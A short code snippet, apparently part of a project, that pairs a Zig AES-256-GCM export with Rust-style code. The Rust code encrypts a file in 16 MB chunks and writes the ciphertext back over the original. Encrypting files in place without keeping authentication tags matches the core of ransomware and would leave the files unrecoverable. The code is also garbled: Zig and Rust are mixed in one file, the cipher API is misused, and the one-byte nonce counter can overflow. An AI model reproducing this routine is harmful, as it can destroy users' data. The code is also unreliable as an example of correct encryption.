// src/encryption.zig
const std = @import("std");
const aes = std.crypto.aead.aes_gcm.Aes256Gcm;

pub export fn encrypt_block(
    data: [*]u8,
    len: usize,
    key: *const [32]u8,
    nonce: *const [12]u8,
) void {
    var gcm = aes.init(key.*, nonce.*);
    gcm.encrypt(data[0..len], data[0..len], &.{}, data[0..len]);
}

// เรียกจาก Rust
extern "C" {
    fn encrypt_block(data: *u8, len: usize, key: *const [32]u8, nonce: *const [12]u8);
}

pub fn encrypt_file_fast(path: &PathBuf, aes_key: &[32]u8) {
    let mut file = std::fs::OpenOptions::new().read(true).write(true).open(path).unwrap();
    let mut buffer = vec![0u8; 16 * 1024 * 1024]; // 16MB chunks
    
    let mut nonce = [0u8; 12];
    OsRng.fill_bytes(&mut nonce[..8]);
    
    while let Ok(n) = file.read(&mut buffer) {
        if n == 0 { break; }
        encrypt_block(buffer.as_mut_ptr(), n, aes_key, &nonce);
        nonce[11] += 1; // increment counter
        file.seek(SeekFrom::Current(-(n as i64))).unwrap();
        file.write_all(&buffer[..n]).unwrap();
    }
}